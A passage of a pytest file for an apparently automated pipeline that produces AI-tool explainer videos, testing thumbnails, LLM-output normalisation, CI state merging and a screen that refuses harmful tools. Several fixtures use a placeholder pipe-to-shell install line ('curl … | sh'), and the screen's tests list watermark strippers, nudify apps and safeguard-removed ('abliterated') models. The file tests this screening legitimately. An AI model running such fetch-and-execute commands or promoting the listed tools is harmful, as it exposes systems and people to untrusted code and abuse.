    d = ImageDraw.Draw(Image.new("RGB", (sh.VW, sh.VH)))
    for hook in ("Anthropic benchmark methodology quietly changed again",
                 "The new model beats every open source rival",
                 "54% already had an incident",
                 "Why the price drop backfires"):
        lines, size = sh._wrap_hook(hook, sh._overlay_font)
        assert 1 <= len(lines) <= 2
        assert " ".join(lines).replace("…", "").strip() == hook, f"dropped words from {hook!r}"
        f = sh._overlay_font(size)
        for ln in lines:
            assert d.textlength(ln, font=f) <= sh.VW - 2 * sh.HOOK_MARGIN, f"{ln!r} overflows"


def test_hook_wrap_ellipsises_rather_than_cutting_silently():
    """A hook too long for two measured lines is marked as cut, not truncated
    invisibly — the viewer can see the sentence did not end there."""
    from factverse import shorts as sh
    from factverse import branding as br
    lines, _ = sh._wrap_hook(" ".join(["extraordinarily"] * 12), sh._overlay_font)
    assert len(lines) == 2 and lines[-1].endswith("…")


def test_normalize_moments_survives_raw_llm_shapes():
    """eng.find_best_moments ends in `return d["moments"]` on raw Gemini JSON and
    make_shorts indexed it directly: "scene_num": "4" raised TypeError inside
    min(), "hook_text": null raised AttributeError on .split(), and a dict-shaped
    "moments" raised on the slice — unwinding past the finished video, the
    thumbnail and EVERY record_run call, so the render died with no ledger row.
    Same class as the C.1 `tags` comma-string; same treatment normalize_shorts_meta
    already gives the sibling call."""
    from factverse import shorts as sh
    ok = sh.normalize_moments([{"scene_num": "4", "hook_text": "a real hook"}], 12)
    assert ok == [{"scene_num": 4, "hook_text": "a real hook"}]
    assert sh.normalize_moments({"scene_num": 4}, 12) == []          # dict, not list
    assert sh.normalize_moments("moments", 12) == []
    assert sh.normalize_moments(None, 12) == []
    assert sh.normalize_moments([3, "x", None], 12) == []            # bare entries
    # an unusable scene_num falls back to the module's long-standing default of 3
    assert sh.normalize_moments([{"scene_num": None, "hook_text": "h"}], 12) == \
        [{"scene_num": 3, "hook_text": "h"}]
    assert sh.normalize_moments([{"scene_num": 99, "hook_text": "h"}], 12)[0]["scene_num"] == 12
    assert sh.normalize_moments([{"scene_num": 4, "hook_text": 54}], 12)[0]["hook_text"] == "54"
    assert sh.normalize_moments([{"scene_num": 4, "hook_text": "  "}], 12) == []


def test_make_shorts_returns_empty_instead_of_raising_on_bad_moments(monkeypatch):
    """The raise happened after the long-form video and thumbnail were rendered
    and before anything was uploaded — no ledger row of any status was written."""
    from factverse import shorts as sh
    monkeypatch.setattr(sh.eng, "dur", lambda v: 300.0)
    monkeypatch.setattr(sh.eng, "find_best_moments", lambda s: {"scene_num": "4"})
    script = {"scenes": [{"narration": f"s{i}"} for i in range(12)]}
    assert sh.make_shorts("v.mp4", script, [], max_count=2) == []


# --------------------------------------------------------------- thumbnail
def test_thumbnail_headline_is_measured_against_the_frame():
    """Both older composers picked a size off a CHARACTER-count ladder and drew
    it at x=54/56 with no measurement. "OPENAI QUIETLY SHIPPED A NEW REASONING
    MODEL" measures 1296px at the ladder's own floor of 92px — 72px off a 1280px
    frame. make_tool_thumb, written later for v3, already measured; the two
    older composers never got it."""
    from PIL import Image, ImageDraw
    from factverse import thumbnail as th
    d = ImageDraw.Draw(Image.new("RGB", (th.W, th.H)))
    for text in ("OPENAI QUIETLY SHIPPED A NEW REASONING MODEL",
                 "AI JUST CHANGED EVERYTHING", "FREE", "GPT-5 BENCHMARKS LEAKED"):
        lines = th._wrap_two(text)
        size, font = th._headline_font(lines, th.X_EDGE)
        assert max(d.textlength(l, font=font) for l in lines) <= th.W - 2 * th.X_EDGE, \
            f"{text!r} overflows at size {size}"


def test_thumbnail_falls_back_to_the_title_when_thumb_text_is_empty(monkeypatch):
    """thumb_text is optional — _validate_script does not require it — and
    _wrap_two("") returns [], so both composers skipped the headline block and
    still SAVED and returned the image: a graded photo with no text on it. The
    confidence router's packaging term scored the missing thumb_text at 0.7 and
    never learned the thumbnail came out blank."""
    from factverse import thumbnail as th
    assert th._headline("", "OpenAI Ships A New Model") == "OpenAI Ships A New Model"
    assert th._headline("   ", "OpenAI Ships A New Model") == "OpenAI Ships A New Model"
    assert th._headline("REAL HOOK", "the title") == "REAL HOOK"
    assert th._headline("", "") == ""


def test_tool_thumb_whitespace_text_still_gets_words():
    """`thumb_text or "FREE AI TOOL"` never fired for a whitespace string — a
    whitespace value is truthy, so .split()[:4] produced [] and the tool
    thumbnail published with no overlay at all."""
    from factverse import thumbnail as th
    assert th._headline("   ", "") == ""
    words = " ".join((th._headline("   ", "") or "FREE AI TOOL").split()[:4])
    assert words == "FREE AI TOOL"


# --------------------------------------------------------------- l2 + run state
def test_failed_splice_does_not_consume_or_record_the_human_clip(monkeypatch, tmp_path):
    """splice() returned the same `video` string on success and on failure, so
    inject() could not tell them apart: a failed splice still consumed the clip
    PERMANENTLY (each is usable at most once) and still wrote it into the run
    record as evidence of human insight — which also satisfies the
    require_insight_block O1 gate, the one gate whose whole job is to refuse to
    publish without a human take."""
    from factverse import l2
    marked = []
    monkeypatch.setattr(l2, "next_clip",
                        lambda kind: tmp_path / ("c.mp3" if kind == "cold_open" else "i.mp3"))
    monkeypatch.setattr(l2, "build_human_segment", lambda w, o, label="": str(o))
    monkeypatch.setattr(l2, "splice", lambda v, s, at: None)          # every splice fails
    monkeypatch.setattr(l2, "_mark_used", lambda k, n: marked.append((k, n)))
    monkeypatch.setattr(l2, "_dur", lambda p: 20.0)
    video, rec = l2.inject("v.mp4", 100.0)
    assert video == "v.mp4"                       # the untouched video is still returned
    assert rec == {"cold_open": None, "insight": None}, rec
    assert marked == [], "a failed splice burned a one-use clip"


def test_successful_splice_consumes_and_records_the_clip(monkeypatch, tmp_path):
    from factverse import l2
    marked = []
    monkeypatch.setattr(l2, "next_clip",
                        lambda kind: tmp_path / ("c.mp3" if kind == "cold_open" else "i.mp3"))
    monkeypatch.setattr(l2, "build_human_segment", lambda w, o, label="": str(o))
    monkeypatch.setattr(l2, "splice", lambda v, s, at: v)
    monkeypatch.setattr(l2, "_mark_used", lambda k, n: marked.append((k, n)))
    monkeypatch.setattr(l2, "_dur", lambda p: 20.0)
    _, rec = l2.inject("v.mp4", 100.0)
    assert rec == {"cold_open": "c.mp3", "insight": "i.mp3"}
    assert marked == [("cold_open", "c.mp3"), ("insight", "i.mp3")]


def test_every_state_file_the_run_writes_survives_the_ci_state_save():
    """The CI state-save stashes a list of files, then `git checkout -B main
    origin/main` throws the run's branch away. A tracked state file that is in
    neither the stash list nor state_merge.FILES is silently reverted on EVERY
    run — for l2_usage.json that means "each clip used at most once" is
    unenforceable in CI and the same human cold open would be injected into
    every video."""
    from factverse import state_merge
    root = Path(__file__).resolve().parent.parent
    wf = (root / ".github" / "workflows" / "publish.yml").read_text(encoding="utf-8")
    for name in ("state/l2_usage.json", "state/stock_ledger.json"):
        assert name in state_merge.FILES, f"{name} is not union-merged"
        assert name in wf, f"{name} is not stashed before the checkout"
    # everything state_merge knows how to merge must also be stashed, or the
    # merge runs against origin/main's copy of a file the run already replaced
    for name in state_merge.FILES:
        assert name in wf, f"{name} is merged but never stashed"


def test_l2_usage_and_stock_ledger_merge_by_their_own_shapes():
    """Both are dicts, and merge_file's fallback is an ordered LIST union — so
    simply adding them to FILES would have raised TypeError inside the CI
    state-save step and lost every state file, not just these two."""
    import json as _json
    from factverse import state_merge as sm
    used = sm.merge_file("state/l2_usage.json",
                         '{"cold_open": ["a.mp3"], "insight": ["i1.mp3"]}',
                         '{"cold_open": ["b.mp3", "a.mp3"]}')
    assert _json.loads(used) == {"cold_open": ["b.mp3", "a.mp3"], "insight": ["i1.mp3"]}
    led = sm.merge_file("state/stock_ledger.json",
                        '{"1": "2026-08-20T10:00:00", "2": "2026-08-24T10:00:00"}',
                        '{"1": "2026-08-22T10:00:00", "3": "2026-08-23T10:00:00"}')
    assert _json.loads(led) == {"1": "2026-08-22T10:00:00",     # later sighting wins
                                "2": "2026-08-24T10:00:00",     # ours only
                                "3": "2026-08-23T10:00:00"}     # theirs only


# --------------------------------------------------------------- step5_build
def test_scene_keeps_its_full_duration_when_a_clip_fails_to_encode():
    """The multi-clip branch discarded safe_run's return and appended only the
    subs that landed, then concatenated whatever survived. One failed clip left
    the scene short by its whole share — and because the audio is the master
    track and every later scene simply follows, the REST of the video slid
    earlier against the narration. Multi-clip scenes are the default
    (dl_clips(count=2))."""
    import importlib
    eng = importlib.import_module("factverse_engine")
    # 3 clips over a 30s scene = 10s each; if one fails the survivors take 15s
    assert eng.sub_durations(30.0, 3, 3) == [10.0, 10.0, 10.0]
    assert eng.sub_durations(30.0, 3, 2) == [15.0, 15.0]
    assert eng.sub_durations(30.0, 3, 1) == [30.0]
    assert eng.sub_durations(30.0, 3, 0) == []
    # the scene's total is always preserved
    for survived in (1, 2, 3):
        assert abs(sum(eng.sub_durations(30.0, 3, survived)) - 30.0) < 1e-9


# ------------------------------------------- v3-C.4: suitability screen precision
def test_prose_words_do_not_reject_a_readme():
    """Measured 2026-08-24 over 28 flagship AI tools: 'bypass' and 'crack' are ordinary
    documentation words. unsloth's own Windows install line is
    `set-executionpolicy -scope process -executionpolicy bypass`, ComfyUI binds ctrl+b to
    'bypass selected nodes', and transformers ships a 'wise-cracking robot' example prompt.
    All three were refused. A word that only means something when it NAMES the tool must
    screen the title, not 5,000 chars of prose."""
    from factverse import gates
    unsloth = (r"git clone unsloth && cd unsloth && set-executionpolicy -scope process "
               r"-executionpolicy bypass .\install.ps1 --local. " * 20)
    assert not gates.tool_unsuitable("unslothai/unsloth: finetune LLMs 2x faster", unsloth)[0]
    comfy = "Keybindings: ctrl + b bypass selected nodes, ctrl + m mute selected nodes. " * 20
    assert not gates.tool_unsuitable("comfyanonymous/ComfyUI: node-based diffusion UI", comfy)[0]
    hf = "chat = [{'role': 'system', 'content': 'you are a sassy, wise-cracking robot'}]. " * 20
    assert not gates.tool_unsuitable("huggingface/transformers", hf)[0]
    # ...but a tool NAMED for the act is still refused on the title alone
    assert gates.tool_unsuitable("GPTBypass: bypass any AI detector in one click")[0]
    assert gates.tool_unsuitable("cracked-ai: keygen for paid AI apps")[0]


def test_a_detector_is_not_blocked_by_its_own_subject():
    """Measured 2026-08-24: 6 of 11 defensive tools were refused by the subject they defend
    against — including the official C2PA SDK and CLI (the term was added to block provenance
    STRIPPERS and it blocked the STANDARD), two deepfake DETECTORS and two NSFW classifiers.
    A 'how to detect this' video is the utility lane's best content, not its worst."""
    from factverse import gates
    nsfw = ("NSFW detection machine learning model trained on 60+ gigs of data. "
            "Keras model of NSFW detector. " * 20)
    assert not gates.tool_unsuitable("GantMan/nsfw_model: Keras model of NSFW detector", nsfw)[0]
    dfdc = "Deepfake detection (DFDC) solution. Face forgery detection articles. " * 20
    assert not gates.tool_unsuitable("selimsef/dfdc_deepfake_challenge", dfdc)[0]
    c2pa = ("Rust SDK for the core C2PA (Coalition for Content Provenance and Authenticity) "
            "specification. Command line tool for displaying and adding C2PA manifests. " * 20)
    assert not gates.tool_unsuitable("contentauth/c2pa-rs: Rust SDK for C2PA", c2pa)[0]

    # the control: a stripper names the very same standards and is still refused
    stripper = ("Agent skill + stdlib python service that strips multi-vendor AI provenance "
                "marks from text and files. Clears C2PA plus metadata, covers class-level "
                "marks from gemini/synthid-text. " * 20)
    assert gates.tool_unsuitable("ShadowAqueduct/watermark-remover", stripper)[0]
    # 'undetectable' and 'anti-detection' are evasion claims, never a detector
    assert gates.tool_unsuitable("x/y", "Undetectable deepfake generator. " * 40)[0]
    assert gates.tool_unsuitable("x/y", "Deepfake video with anti-detection technology. " * 40)[0]


def test_the_live_stripper_is_caught_on_its_own_name():
    """Measured 2026-08-24: 'ShadowAqueduct/watermark-remover: Purge multi-vendor AI
    watermarks' PASSED the title screen. The list held 'watermark remov' (space) and
    'watermarks-remover' (plural); the repo is 'watermark-remover'. It reached script_tool
    and was rejected only because its README quotes the OTHER repo's name in ASCII art."""
    from factverse import gates
    for title in [
        "ShadowAqueduct/watermark-remover: Purge multi-vendor AI watermarks",
        "unwatermark.ai — remove any watermark in one click",
        "XTTS: instant voice cloning from 6 seconds of audio",
        "nudify studio", "DeepNude AI",
        "Qwen3-27B-abliterated", "OBLITERATUS/Qwen3.8-27B-OBLITERATED — trending",
        "AI Humanizer: make GPT text read as human",
    ]:
        assert gates.tool_unsuitable(title)[0], f"passed the title screen: {title}"
    # the C.1 acceptance criterion still holds — these must stay teachable
    for ok in ["unsloth/Qwen3.8-27B-GGUF — trending model",
               "MarkItDown converts Office files to Markdown",
               "Qwen/Qwen3.8-27B — trending image text to text on Hugging Face"]:
        assert not gates.tool_unsuitable(ok)[0], f"wrongly refused: {ok}"


def test_github_candidates_ground_in_the_raw_readme():
    """Measured 2026-08-24: fetch_text on a github.com page returns a mean 1,637 chars of
    GitHub chrome ('You signed in with another tab or window', the file listing) before the
    README starts, so only ~3,360 chars of README are ever read — and that chrome is handed
    to the LLM as 'SOURCE EXCERPT (ground every claim in this)' and to gates.fact_check.
    Hugging Face was given the raw card in C.1 decision 2; GitHub never was."""
    assert (ap._gh_readme_url("https://github.com/org/repo")
            == "https://raw.githubusercontent.com/org/repo/HEAD/README.md")
    assert (ap._gh_readme_url("https://github.com/org/repo/")
            == "https://raw.githubusercontent.com/org/repo/HEAD/README.md")
    assert ap._gh_readme_url("https://huggingface.co/org/model") == ""
    assert ap._gh_readme_url("https://github.com/org") == ""          # an owner, not a repo
    assert ap._gh_readme_url("https://github.com/org/repo/issues/3") == ""


def test_script_tool_falls_back_to_the_page_when_the_raw_readme_is_missing(monkeypatch):
    """Unlike Hugging Face (C.1 decision 2), the GitHub fallback is kept: the hub's fallback
    was a Jinja template that reads as real, while GitHub's is merely chrome-padded — the
    behaviour shipping today. A repo whose readme is .rst or lowercase must still work."""
    seen = []

    def fake_fetch(u, limit=4000):
        seen.append(u)
        return "" if "raw.githubusercontent.com" in u else "genuine readme prose. " * 300

    monkeypatch.setattr(ap, "fetch_text", fake_fetch)
    monkeypatch.setattr(ap.llm, "generate_json", lambda *a, **k: {})
    monkeypatch.setattr(ap, "_validate_script", lambda *a, **k: None)
    ap.script_tool({"title": "o/r", "source": "github", "url": "https://github.com/o/r"})
    assert seen[0] == "https://raw.githubusercontent.com/o/r/HEAD/README.md"
    assert seen[1] == "https://github.com/o/r", "a missing raw README must fall back to the page"


# ------------------------------------------------- v3-E: receipts + packaging precision
class _FakeResp:
    def __init__(self, code=200, body=None):
        self.status_code = code
        self._body = body or {}
        self.headers = {"content-type": "application/json"}
    def json(self):
        return self._body


def test_verified_facts_reach_the_writer_and_survive_rewrites(monkeypatch):
    """v3-E #1: sources.py fetches stars and throws them away; the prompt demands
    'stars, size, price' with no numbers to satisfy it. Measured: the last two live
    scripts carried ~0.1-0.25 digit-tokens per 100 words and plan_cards returned []."""
    def fake_get(url, **kw):
        if "api.github.com/repos/" in url:
            return _FakeResp(200, {"stargazers_count": 12345,
                                   "license": {"spdx_id": "MIT"},
                                   "pushed_at": "2026-08-20T00:00:00Z",
                                   "open_issues_count": 42})
        raise AssertionError("unexpected GET " + url)
    monkeypatch.setattr(ap.requests, "get", fake_get)
    facts = ap._verified_facts("https://github.com/org/repo")
    assert facts["stars"] == 12345 and facts["license"] == "MIT"

    # the fetch NEVER raises the day away
    def boom(*a, **k):
        raise RuntimeError("net down")
    monkeypatch.setattr(ap.requests, "get", boom)
    assert ap._verified_facts("https://github.com/org/repo") == {}
    assert ap._verified_facts("https://example.com/x") == {}

    # the writer sees the numbers, the script carries them, the rewrite passes keep them
    prompts = []
    monkeypatch.setattr(ap, "fetch_text",
                        lambda u, limit=4000: "install: ```\npip install repo\n``` prose. " * 40)
    monkeypatch.setattr(ap, "_verified_facts", lambda u: {"stars": 12345, "license": "MIT"})
    monkeypatch.setattr(ap, "_top_issues", lambda u: [])
    monkeypatch.setattr(ap.llm, "generate_json", lambda p, **k: prompts.append(p) or None)
    ap.script_tool({"title": "org/repo: helpful", "source": "gh",
                    "url": "https://github.com/org/repo"})
    assert "VERIFIED FACTS" in prompts[0] and "12345" in prompts[0].replace(",", "")
    assert "verified_facts" in ap._CARRY, \
        "a script-level key not in _CARRY is DROPPED by every rewrite pass (the documented trap)"


def test_a_command_the_readme_never_shows_cannot_ship(monkeypatch):
    """v3-E #2: only prompt text enforces the copy-paste contract; a hallucinated flag
    lands on the code card, the description AND the PDF. Containment is pure."""
    g = "Install with:\n```\npip   install\n  ollama\n```\nthen run it."
    assert ap.command_grounded("pip install ollama", g)
    assert ap.command_grounded("pip install ollama • run it", g)
    assert not ap.command_grounded("pip install ollama --turbo-flag", g)

    # script_tool: an ungrounded deliverable is REPLACED by the readme's first fenced block
    monkeypatch.setattr(ap, "fetch_text",
                        lambda u, limit=4000: ("intro prose. ```\ncurl -fsSL https://x.sh | sh\n``` "
                                               "more prose. " * 30))
    monkeypatch.setattr(ap, "_verified_facts", lambda u: {})
    monkeypatch.setattr(ap, "_top_issues", lambda u: [])
    monkeypatch.setattr(ap.llm, "generate_json", lambda p, **k: {"x": 1})
    monkeypatch.setattr(ap, "_validate_script", lambda *a, **k: {
        "title": "T", "deliverable": {"kind": "command",
                                      "text": "curl -fsSL https://x.sh | sh --invented",
                                      "url": "https://github.com/o/r"}})
    s = ap.script_tool({"title": "o/r", "source": "gh", "url": "https://github.com/o/r"})
    assert s["deliverable"]["text"] == "curl -fsSL https://x.sh | sh"

    # ...and a readme with NO fenced command rejects the candidate like no-deliverable
    monkeypatch.setattr(ap, "fetch_text", lambda u, limit=4000: "prose only, no fences. " * 60)
    assert ap.script_tool({"title": "o/r", "source": "gh",
                           "url": "https://github.com/o/r"}) is None


def test_a_number_the_video_never_says_is_stripped_from_the_packaging():
    """v3-E #3: the 0821 run shipped 'Secret AI Cash Cow?' + 'AI $$ Backlash' + a
    'how much' hook over 17 scenes with ZERO dollar figures. fact_check only sees claims
    that EXIST — an absent promised number is invisible to every gate."""
    from factverse import gates
    ok = {"title": "Ollama hits 54% adoption in a year", "thumb_text": "54% FREE",
          "scenes": [{"narration": "adoption crossed 54 percent this year"}],
          "verified_facts": {}}
    r = gates.packaging_payoff(ok)
    assert r["ok"] and ok["thumb_text"] == "54% FREE"

    bad = {"title": "This tool is 97% faster than GPT", "thumb_text": "97% FASTER",
           "scenes": [{"narration": "it is very fast, no benchmark was given"}],
           "verified_facts": {}}
    r = gates.packaging_payoff(bad)
    assert not r["ok"] and r["fixed"]
    # digitless residue is mangled by definition — the review reproduced "K STARS"
    # burned on a thumbnail. Blank it; the composers' `or title` fallback takes over.
    assert bad["thumb_text"] == ""
    assert "97" not in bad["title"] and "GPT" in bad["title"]

    # the magnitude suffix strips WITH its number, and rounding is not support:
    # verified 179,234 does not license a thumb that claims 180K
    kres = {"title": "A fine tool for everyone", "thumb_text": "180K STARS",
            "scenes": [{"narration": "one hundred seventy nine thousand stars"}],
            "verified_facts": {"stars": 179234}}
    gates.packaging_payoff(kres)
    assert kres["thumb_text"] == "", f"residue survived: {kres['thumb_text']!r}"

    # token-exact support: a fabricated 10 must not ride on a 2010 in the text
    fab = {"title": "It makes you 10x faster today", "thumb_text": "FREE",
           "scenes": [{"narration": "released back in 2010, it is quick"}],
           "verified_facts": {}}
    r = gates.packaging_payoff(fab)
    assert not r["ok"] and "10" not in fab["title"]

    # digits glued into a product name are NOT packaging numbers
    gpt = {"title": "GPT-5.6 explained for builders", "thumb_text": "FREE",
           "scenes": [{"narration": "no digits spoken"}], "verified_facts": {}}
    assert gates.packaging_payoff(gpt)["ok"] and gpt["title"] == "GPT-5.6 explained for builders"

    # the hands-on template is tool-lane ONLY — a gutted news title stays stripped
    news_gut = {"title": "40% off", "thumb_text": "OK", "format": "news",
                "signal_title": "reuters.com: markets",
                "scenes": [{"narration": "no numbers"}], "verified_facts": {}}
    gates.packaging_payoff(news_gut)
    assert "How to use" not in news_gut["title"]

    # verified_facts count as support — the receipts ARE the source of packaging numbers
    vf = {"title": "179,314 stars: the free private AI", "thumb_text": "179,314 STARS. FREE.",
          "scenes": [{"narration": "the stars keep climbing"}],
          "verified_facts": {"stars": 179314}}
    r = gates.packaging_payoff(vf)
    assert r["ok"] and "179,314" in vf["thumb_text"]

    # stripping that guts the title falls back to the honest template
    gut = {"title": "40% off", "thumb_text": "OK", "format": "tool",
           "signal_title": "ollama/ollama: run models",
           "scenes": [{"narration": "no numbers here"}], "verified_facts": {}}
    gates.packaging_payoff(gut)
    assert gut["title"] == "How to use ollama (free)"


def test_the_limitation_scene_is_offered_real_issues(monkeypatch):
    """v3-E #4: the 'honest limitation' is currently invented from a vendor README that
    never admits limits. Top-commented open issues are the only permitted basis."""
    def fake_get(url, **kw):
        if "/issues" in url:
            return _FakeResp(200, [{"title": "OOM on 8GB machines"},
                                   {"title": "Slow first token on CPU"}])
        return _FakeResp(200, {"stargazers_count": 1})
    monkeypatch.setattr(ap.requests, "get", fake_get)
    issues = ap._top_issues("https://github.com/org/repo")
    assert issues == ["OOM on 8GB machines", "Slow first token on CPU"]

    # PRs are issues too in the GitHub API — they must not become "limitations"
    def pr_get(url, **kw):
        return _FakeResp(200, [{"title": "PR: add feature", "pull_request": {"url": "x"}},
                               {"title": "real bug"}])
    monkeypatch.setattr(ap.requests, "get", pr_get)
    assert ap._top_issues("https://github.com/org/repo") == ["real bug"]

    prompts = []
    monkeypatch.setattr(ap, "fetch_text",
                        lambda u, limit=4000: "x ```\npip install repo\n``` y. " * 40)
    monkeypatch.setattr(ap, "_verified_facts", lambda u: {})
    monkeypatch.setattr(ap, "_top_issues", lambda u: ["OOM on 8GB machines"])
    monkeypatch.setattr(ap.llm, "generate_json", lambda p, **k: prompts.append(p) or None)
    ap.script_tool({"title": "org/repo", "source": "gh", "url": "https://github.com/org/repo"})
    assert "OOM on 8GB machines" in prompts[0]


def test_thumb_contract_demands_a_declarative_number():
    """v3-E #5: both example strings in the old contract were hedge questions
    ('CHEAPER THAN GPT?'); HAL ships numeric declaratives ('-33%', 'THE FREE ONE')."""
    c = ap._output_contract("10-14", "50-70")
    line = c.split("thumb_text:")[1].split("\n-")[0]
    assert "?" not in line, "the thumb_text contract line must not model a question"
    assert "FREE" in line


def test_tool_chapters_need_no_llm(monkeypatch):
    """v3-E #6: the tool video's anatomy is fixed by its own prompt, so chapters are
    derivable — and the LLM version shipped 'Fragile Trust Broken' and auto-titlecased
    'Ai' on two live public descriptions."""
    def no_llm(*a, **k):
        raise AssertionError("tool_chapters must not call the LLM")
    monkeypatch.setattr(ap.llm, "generate_json", no_llm)
    script = {"format": "tool", "signal_title": "ollama/ollama: run models",
              "scenes": [
                  {"narration": "By the end you will run a private AI."},
                  {"narration": "The tool is Ollama, open source."},
                  {"narration": "Getting it is one install command in the terminal."},
                  {"narration": "Now the fun part, three things to make."},
                  {"narration": "More uses here."},
                  {"narration": "Honest limit: skip it if your machine is low on RAM."},
                  {"narration": "The exact command is in the description."}]}
    starts = [0.0, 11.0, 22.0, 33.0, 44.0, 55.0, 66.0]
    out = ap.tool_chapters(script, starts, 6.0)
    assert out.startswith("0:00 What ollama Does")
    assert "0:28 Install ollama" in out          # 22 + 6 shift
    assert "0:39 3 Things to Build" in out
    assert "1:01 Who Should Skip It" in out
    assert "1:12 The Exact Command" in out

    # a script without a recognisable install scene falls back (returns "")
    flat = {"format": "tool", "scenes": [{"narration": f"scene {i}"} for i in range(7)]}
    assert ap.tool_chapters(flat, starts, 0.0) == ""
    # a news script never takes this path
    script["format"] = "news"
    assert ap.tool_chapters(script, starts, 6.0) == ""


def test_pinned_comment_carries_the_command_on_tool_videos():
    """v3-E #7: the only API-writable engagement surface posted a news question under
    tool videos; the two things a tool viewer opens comments for are the command and
    the PDF."""
    tool = {"format": "tool",
            "deliverable": {"kind": "command", "text": "pip install ollama"},
            "cheat_sheet": "2026-08-24-x.pdf"}
    txt = ap.pinned_comment(tool)
    assert "pip install ollama" in txt
    assert site.public_url("2026-08-24-x.html") in txt
    news = {"format": "news"}
    assert "Sources are in the description" in ap.pinned_comment(news, "https://prev")
    assert "https://prev" in ap.pinned_comment(news, "https://prev")


def test_pdf_meta_line_renders_the_receipts():
    """v3-E #8: HAL's field guide stamps stars+license+date per item; ours renders the
    same line from verified_facts and disappears cleanly without them."""
    import datetime as _dt
    s = {"verified_facts": {"stars": 179314, "license": "MIT"}}
    line = deliverable.meta_line(s)
    assert "179,314 stars" in line and "MIT" in line
    assert "★" not in line, "JetBrainsMono has no star glyph — it renders as tofu"
    assert _dt.date.today().isoformat() in line
    assert deliverable.meta_line({}) == ""
    assert deliverable.meta_line({"verified_facts": {}}) == ""


def test_brand_assets_regenerate_when_the_brand_changes(tmp_path, monkeypatch):
    """v3-E #10: the sting/banner still sell v2 news ('AI NEWS, DECODED') while the
    default lane is tools — and a Studio rename must apply itself on the next run,
    not wait for someone to remember to delete assets/."""
    from factverse import branding, config as fv2
    calls = []
    monkeypatch.setattr(fv2, "ASSETS", tmp_path)
    monkeypatch.setattr(fv2, "BRAND_ASSETS", tmp_path)   # v3-CL: bumpers live here now
    monkeypatch.setattr(branding, "make_intro", lambda p: calls.append("intro"))
    monkeypatch.setattr(branding, "make_outro", lambda p: calls.append("outro"))
    monkeypatch.setattr(branding, "bumper_ok", lambda p: True)

    branding.ensure_assets()                      # no stamp yet -> regen
    assert calls == ["intro", "outro"]
    branding.ensure_assets()                      # stamp matches -> no regen
    assert calls == ["intro", "outro"]
    monkeypatch.setattr(fv2, "CHANNEL_NAME", "ToolDojo-Renamed")
    branding.ensure_assets()                      # brand changed -> regen
    assert calls == ["intro", "outro", "intro", "outro"]


def test_elevenlabs_seam_is_off_by_default_and_fails_soft(monkeypatch, tmp_path):
    """v3-E #11: the paid voice is a flag + key + voice id, all absent by default —
    merging it costs nothing. With a stubbed API it yields word timings; any failure
    must reach the kokoro/edge chain unchanged."""
    from factverse import tts_eleven
    monkeypatch.delenv("ELEVENLABS_API_KEY", raising=False)
    assert not tts_eleven.available()

    # character alignment -> word timings, pure
    words = tts_eleven._words_from_chars(
        list("hi you"), [0.0, 0.1, 0.2, 0.3, 0.4, 0.5],
        [0.1, 0.2, 0.3, 0.4, 0.5, 0.6])
    assert words == [(0.0, 0.2, "hi"), (0.3, 0.6, "you")]

    # synthesize_voice prefers the seam when available...
    monkeypatch.setattr(ap.tts_eleven, "available", lambda: True)
    monkeypatch.setattr(ap.tts_eleven, "synth",
                        lambda text, out: (str(tmp_path / "v.mp3"), [(0.0, 1.0, "hi")]))
    audio, words = ap.synthesize_voice("hi", {})
    assert audio.endswith("v.mp3") and words == [(0.0, 1.0, "hi")]

    # ...and ANY failure falls through to the existing chain
    monkeypatch.setattr(ap.tts_eleven, "synth", lambda text, out: None)
    monkeypatch.setattr(ap.tts_kokoro, "available", lambda: False)
    monkeypatch.setattr(ap.captions, "synth_with_words",
                        lambda *a, **k: [(0.0, 0.5, "edge")])
    audio, words = ap.synthesize_voice("hi", {})
    assert words == [(0.0, 0.5, "edge")]


def test_the_wordmark_follows_the_configured_name(monkeypatch):
    """v3-E #10/#12: the sting hardcoded AI+PULSE, so the ToolDojo rename would have
    shipped bumpers selling the old channel — the demo frame caught it."""
    from factverse import branding, config as fv2
    monkeypatch.setattr(fv2, "CHANNEL_NAME", "ToolDojo")
    assert branding._wordmark_parts() == ("TOOL", "DOJO")
    monkeypatch.setattr(fv2, "CHANNEL_NAME", "AI Pulse")
    assert branding._wordmark_parts() == ("AI", "PULSE")
    monkeypatch.setattr(fv2, "CHANNEL_NAME", "Zenith")
    assert branding._wordmark_parts() == ("ZENITH", "")


def test_review_fixes_stay_fixed(monkeypatch, tmp_path):
    """The four remaining confirmed findings from the v3-E adversarial review,
    each pinned so the fix cannot silently regress."""
    # 1. A dialogue script never reaches the single-voice paid seam — one voice
    #    interviewing itself is worse than two free voices.
    calls = []
    monkeypatch.setattr(ap.tts_eleven, "available", lambda: True)
    monkeypatch.setattr(ap.tts_eleven, "synth",
                        lambda text, out: calls.append("eleven") or ("v.mp3", [(0, 1, "x")]))
    monkeypatch.setattr(ap.tts_kokoro, "available", lambda: False)
    monkeypatch.setattr(ap.captions, "synth_with_words", lambda *a, **k: [(0.0, 0.5, "edge")])
    dialogue = {"scenes": [{"narration": "hello there", "speaker": "a"},
                           {"narration": "hi back", "speaker": "b"}]}
    ap.synthesize_voice("hello there . . . hi back", dialogue)
    assert calls == [], "a two-speaker script must fall through to the free multi-voice chain"

    # 2. The " . . . " scene separators must not become punctuation-only "words" —
    #    captions and scene sync were never built to receive one.
    from factverse import tts_eleven
    span = list("hi . . . yo")
    n = len(span)
    words = tts_eleven._words_from_chars(span, [i * 0.1 for i in range(n)],
                                         [i * 0.1 + 0.1 for i in range(n)])
    assert [w for _, _, w in words] == ["hi", "yo"]

    # 3. fetch_text preserves newlines so the fenced-block repair CAN fire — the
    #    review proved the old collapse made _first_fenced dead in production.
    class _R:
        status_code = 200
        headers = {"content-type": "text/plain"}
        text = ("Intro   prose here.\n\n```shell\ncurl -fsSL https://x.sh | sh\n```\n"
                + "More prose follows. " * 30)
    monkeypatch.setattr(ap.requests, "get", lambda *a, **k: _R())
    g = ap.fetch_text("https://raw.example/readme.md")
    assert ap._first_fenced(g) == "curl -fsSL https://x.sh | sh"
    assert "  " not in g, "runs of spaces must still collapse"

    # 4. build_pdf DRAWS the receipts line (the a25ae56 wiring bug): spy on the
    #    canvas seam, since the TTF encodes glyph ids and CI has no PDF-text lib.
    from reportlab.pdfgen.canvas import Canvas
    drawn, orig = [], Canvas.drawString
    monkeypatch.setattr(Canvas, "drawString",
                        lambda self, x, y, t, **kw: orig(self, x, y, drawn.append(t) or t, **kw))
    s = {"title": "T", "verified_facts": {"stars": 179314, "license": "MIT"},
         "deliverable": {"kind": "command", "text": "x", "url": "u"}}
